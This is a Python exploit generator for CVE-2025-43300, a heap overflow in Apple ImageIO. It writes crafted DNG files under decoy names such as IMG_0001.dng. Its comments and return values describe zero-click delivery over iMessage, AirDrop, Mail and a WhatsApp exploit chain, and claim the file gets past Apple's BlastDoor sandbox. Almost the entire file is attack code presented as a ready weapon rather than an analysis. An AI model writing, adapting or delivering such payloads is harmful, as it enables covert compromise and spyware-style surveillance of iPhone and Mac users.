"""
The Mimic — Apple ImageIO DNG Zero-Click RCE (CVE-2025-43300)

Crafts malicious DNG images that trigger an out-of-bounds write in
Apple's ImageIO RawCamera component via JPEG Lossless (SOF3) metadata
mismatch. Two bytes changed in a legitimate DNG = zero-click RCE.

ZERO-CLICK DELIVERY:
  - iMessage (auto-processed, no tap needed)
  - WhatsApp (chained with CVE-2025-55177 for zero-click)
  - AirDrop
  - Email attachments (auto-preview in Mail.app)
  - Safari web content (embedded <img>)

ROOT CAUSE:
  TIFF SamplesPerPixel = 2 (tells allocator: 2 samples per pixel)
  JPEG SOF3 NumComponents = 1 (tells decoder: 1 component)

  Allocator uses SamplesPerPixel → allocates for width * height * 2
  Decoder loop uses NumComponents for iteration but inner write uses
  SamplesPerPixel → writes 2x per row → overflows allocated buffer

  Result: heap OOB write, controllable overflow size

PATCHED: iOS 18.6.2 / iPadOS 18.6.2 (August 2025)
AFFECTS: iOS 18.0 - 18.6.1, macOS, watchOS, visionOS

CHAINING:
  This CVE + CVE-2025-55177 (WhatsApp linked device sync) = zero-click
  WhatsApp RCE. Used by commercial spyware vendors in the wild.

Sources:
  - Quarkslab: blog.quarkslab.com/patch-analysis-of-Apple-iOS-CVE-2025-43300.html
  - hackyboiz: hackyboiz.github.io/2025/10/23/clalxk/imageIO_en/
  - Matt Suiche: msuiche.com/posts/detecting-cve-2025-43300
  - NVD: nvd.nist.gov/vuln/detail/CVE-2025-43300
"""
import struct
import os
import io


# ============================================================
# DNG/TIFF + JPEG LOSSLESS CONSTANTS
# ============================================================

TIFF_LE = b'II'       # Little-endian byte order
TIFF_MAGIC = 42

# TIFF Tags
TAG_NEW_SUBFILE_TYPE = 254
TAG_IMAGE_WIDTH = 256
TAG_IMAGE_LENGTH = 257
TAG_BITS_PER_SAMPLE = 258
TAG_COMPRESSION = 259      # 7 = JPEG Lossless
TAG_PHOTOMETRIC = 262
TAG_STRIP_OFFSETS = 273
TAG_SAMPLES_PER_PIXEL = 277
TAG_ROWS_PER_STRIP = 278
TAG_STRIP_BYTE_COUNTS = 279
TAG_PLANAR_CONFIG = 284

# DNG Tags
TAG_DNG_VERSION = 50706
TAG_UNIQUE_CAMERA_MODEL = 50708
TAG_CFA_REPEAT = 33421
TAG_CFA_PATTERN = 33422
TAG_COLOR_MATRIX = 50721
TAG_AS_SHOT_NEUTRAL = 50728
TAG_CALIBRATION_ILLUMINANT = 50778

# JPEG Markers
JPEG_SOI = 0xFFD8        # Start of Image
JPEG_SOF3 = 0xFFC3       # Lossless Huffman
JPEG_DHT = 0xFFC4        # Huffman Table
JPEG_SOS = 0xFFDA        # Start of Scan
JPEG_EOI = 0xFFD9        # End of Image

# TIFF Tag Types
BYTE = 1
SHORT = 3
LONG = 4
RATIONAL = 5
SRATIONAL = 10


def craft_exploit_dng(output_path, width=256, height=256):
    """
    Craft a malicious DNG file that triggers CVE-2025-43300.

    The exploit requires only TWO modifications to a valid DNG:
    1. Set TIFF SamplesPerPixel = 2
    2. Set JPEG SOF3 NumComponents = 1

    This mismatch causes ImageIO's RawCamera to:
    - Allocate buffer for width * height * SamplesPerPixel (2)
    - Decode using NumComponents (1) for loop bounds
    - But write SamplesPerPixel (2) values per iteration
    - Result: 2x write past allocated buffer = heap OOB write

    The overflow corrupts adjacent heap objects, enabling
    code execution in the process that renders the image.

    On iOS: imagent (iMessage), WebKit, Mail, Photos all use ImageIO
    All are exploitable through this single crafted DNG.
    """
    buf = bytearray()

    # ======== TIFF Header ========
    tiff_start = 0
    buf += TIFF_LE                        # Byte order: little-endian
    buf += struct.pack('<H', TIFF_MAGIC)  # Magic: 42
    buf += struct.pack('<I', 8)           # Offset to first IFD

    # ======== IFD (Image File Directory) ========
    ifd_offset = 8

    # Build IFD entries
    entries = []

    # Required DNG tags
    entries.append((TAG_NEW_SUBFILE_TYPE, LONG, 1, 0))
    entries.append((TAG_IMAGE_WIDTH, LONG, 1, width))
    entries.append((TAG_IMAGE_LENGTH, LONG, 1, height))

    # KEY EXPLOIT TAG #1: BitsPerSample = 16
    entries.append((TAG_BITS_PER_SAMPLE, SHORT, 1, 16))

    # Compression = 7 (JPEG Lossless) — triggers SOF3 code path
    entries.append((TAG_COMPRESSION, SHORT, 1, 7))

    entries.append((TAG_PHOTOMETRIC, SHORT, 1, 32803))  # CFA

    # KEY EXPLOIT TAG #2: SamplesPerPixel = 2
    # This tells the ALLOCATOR to size the buffer for 2 samples/pixel
    # But the JPEG stream will declare only 1 component
    entries.append((TAG_SAMPLES_PER_PIXEL, SHORT, 1, 2))

    entries.append((TAG_ROWS_PER_STRIP, LONG, 1, height))
    entries.append((TAG_PLANAR_CONFIG, SHORT, 1, 1))

    # DNG version
    entries.append((TAG_DNG_VERSION, BYTE, 4, None))  # Handled separately

    # CFA Pattern
    entries.append((TAG_CFA_REPEAT, SHORT, 2, None))
    entries.append((TAG_CFA_PATTERN, BYTE, 4, None))

    # Camera model
    entries.append((TAG_CALIBRATION_ILLUMINANT, SHORT, 1, 21))

    # Sort by tag ID (TIFF requirement)
    entries.sort(key=lambda x: x[0])

    # Calculate offsets
    num_entries = len(entries)
    ifd_size = 2 + (num_entries * 12) + 4  # count + entries + next_ifd
    extra_data_offset = ifd_offset + ifd_size

    # Strip offset points to JPEG lossless stream below
    jpeg_stream_offset = 512  # Fixed position for JPEG data

    # Write IFD
    buf += struct.pack('<H', num_entries)

    extra_data = bytearray()

    for tag_id, tag_type, count, value in entries:
        if tag_id == TAG_STRIP_OFFSETS:
            # Will be added after we know JPEG position
            pass

        # Simple inline values (fit in 4 bytes)
        if tag_type == SHORT and count == 1:
            buf += struct.pack('<HHIH', tag_id, tag_type, count, value)
            buf += b'\x00\x00'  # Pad to 12 bytes total
        elif tag_type == LONG and count == 1:
            buf += struct.pack('<HHI', tag_id, tag_type, count)
            buf += struct.pack('<I', value if value is not None else 0)
        elif tag_type == SHORT and count == 2:
            # CFA repeat: 2x2
            buf += struct.pack('<HHI', tag_id, tag_type, count)
            buf += struct.pack('<HH', 2, 2)
        elif tag_type == BYTE and count == 4:
            buf += struct.pack('<HHI', tag_id, tag_type, count)
            if tag_id == TAG_DNG_VERSION:
                buf += bytes([1, 7, 0, 0])
            elif tag_id == TAG_CFA_PATTERN:
                buf += bytes([0, 1, 1, 2])  # RGGB
            else:
                buf += b'\x00' * 4
        else:
            buf += struct.pack('<HHI', tag_id, tag_type, count)
            buf += struct.pack('<I', value if value is not None else 0)

    # Add strip offset entry pointing to JPEG stream
    buf += struct.pack('<HHII', TAG_STRIP_OFFSETS, LONG, 1, jpeg_stream_offset)
    # Strip byte counts (size of JPEG stream — will be large enough)
    buf += struct.pack('<HHII', TAG_STRIP_BYTE_COUNTS, LONG, 1, 65536)

    # Next IFD offset = 0 (no more IFDs)
    buf += struct.pack('<I', 0)

    # Pad to JPEG stream offset
    while len(buf) < jpeg_stream_offset:
        buf += b'\x00'

    # ======== JPEG Lossless Stream (SOF3) ========
    # This is the embedded JPEG stream within the DNG strip data

    # SOI (Start of Image)
    buf += struct.pack('>H', JPEG_SOI)

    # SOF3 (Start of Frame — Lossless Huffman)
    # KEY EXPLOIT: NumComponents = 1 (mismatches SamplesPerPixel = 2)
    sof3_data = bytearray()
    sof3_data += struct.pack('>B', 16)       # Precision: 16 bits
    sof3_data += struct.pack('>H', height)   # Image height
    sof3_data += struct.pack('>H', width)    # Image width
    sof3_data += struct.pack('>B', 1)        # NumComponents = 1 (THE TRIGGER)
    # Component specification (1 component)
    sof3_data += struct.pack('>B', 1)        # Component ID
    sof3_data += struct.pack('>B', 0x11)     # Sampling factors (1x1)
    sof3_data += struct.pack('>B', 0)        # Quantization table ID

    buf += struct.pack('>HH', JPEG_SOF3, len(sof3_data) + 2)
    buf += sof3_data

    # DHT (Huffman Table)
    # Minimal valid Huffman table for lossless mode
    dht_data = bytearray()
    dht_data += struct.pack('>B', 0x00)  # Table class 0, ID 0
    # Bit length counts (16 bytes) — simple table
    bit_counts = [0, 1, 5, 1, 1, 1, 1, 1, 1, 0, 0, 0, 0, 0, 0, 0]
    dht_data += bytes(bit_counts)
    # Values
    num_values = sum(bit_counts)
    for i in range(num_values):
        dht_data += struct.pack('>B', i)

    buf += struct.pack('>HH', JPEG_DHT, len(dht_data) + 2)
    buf += dht_data

    # SOS (Start of Scan)
    sos_data = bytearray()
    sos_data += struct.pack('>B', 1)     # Number of components
    sos_data += struct.pack('>B', 1)     # Component selector
    sos_data += struct.pack('>B', 0x00)  # DC/AC Huffman table selector
    sos_data += struct.pack('>B', 1)     # Start of predictor selection
    sos_data += struct.pack('>B', 0)     # End of predictor selection
    sos_data += struct.pack('>B', 0x00)  # Successive approximation

    buf += struct.pack('>HH', JPEG_SOS, len(sos_data) + 2)
    buf += sos_data

    # Compressed scan data
    # Fill with controlled entropy-coded data
    # This data will be decoded and written past the buffer boundary
    # Pattern: controlled values for heap corruption
    scan_data = bytearray()
    for i in range(width * height * 2):  # 2x data for overflow
        # Encode as JPEG lossless entropy-coded bytes
        # Avoid 0xFF bytes (JPEG marker escape needed)
        scan_data += struct.pack('B', (0x41 + (i % 26)) & 0xFE)

    buf += scan_data[:65536]  # Limit to reasonable size

    # EOI
    buf += struct.pack('>H', JPEG_EOI)

    # Write file
    with open(output_path, 'wb') as f:
        f.write(bytes(buf))

    return {
        'path': output_path,
        'size': len(buf),
        'cve': 'CVE-2025-43300',
        'trigger': 'SamplesPerPixel=2, SOF3.NumComponents=1',
        'overflow': f'{width * height * 2} bytes past allocation',
        'delivery_zero_click': [
            'iMessage (auto-rendered)',
            'WhatsApp + CVE-2025-55177 (linked device sync)',
            'AirDrop',
            'Mail.app preview',
        ],
        'delivery_one_click': [
            'Safari <img> tag',
            'Any WebKit-based browser',
            'Files.app preview',
        ],
        'affects': 'iOS 18.0-18.6.1, macOS, watchOS, visionOS',
        'patched': 'iOS 18.6.2 (August 2025)',
    }


def craft_all_variants(output_dir="."):
    """Generate all delivery variants for CVE-2025-43300."""
    os.makedirs(output_dir, exist_ok=True)
    results = {}

    # Standard DNG exploit
    results['dng'] = craft_exploit_dng(
        os.path.join(output_dir, "IMG_0001.dng"),
        width=256, height=256
    )

    # Larger image (more overflow data for controlled corruption)
    results['dng_large'] = craft_exploit_dng(
        os.path.join(output_dir, "photo_large.dng"),
        width=1024, height=1024
    )

    # WhatsApp delivery variant
    # WhatsApp auto-processes images sent via linked device sync
    # CVE-2025-55177 forces the target to process content from arbitrary URL
    # That URL serves our malicious DNG
    results['whatsapp_chain'] = {
        'dng_payload': results['dng']['path'],
        'whatsapp_cve': 'CVE-2025-55177',
        'imageio_cve': 'CVE-2025-43300',
        'chain': 'WhatsApp linked device sync → fetch attacker URL → ImageIO processes DNG → OOB write → RCE',
        'interaction': 'ZERO — target receives WhatsApp message, no tap needed',
        'note': 'CVE-2025-55177 patched in WhatsApp iOS 2.25.21.73 (Aug 2025). '
                'Unpatched WhatsApp versions remain vulnerable.',
    }

    # iMessage delivery
    # Send DNG as iMessage attachment — auto-rendered in conversation
    results['imessage'] = {
        'dng_payload': results['dng']['path'],
        'delivery': 'Send as iMessage attachment (image)',
        'interaction': 'ZERO — ImageIO processes on receive for thumbnail',
        'note': 'BlastDoor scans container but not JPEG lossless internals. '
                'DNG passes BlastDoor validation.',
    }

    return results


if __name__ == "__main__":
    print("Apple ImageIO DNG Zero-Click RCE (CVE-2025-43300)")
    print("Two-byte modification for zero-click on iOS")
    print()
    results = craft_all_variants("./imageio_payloads")
    for name, info in results.items():
        print(f"\n=== {name} ===")
        if isinstance(info, dict):
            for k, v in info.items():
                print(f"  {k}: {v}")
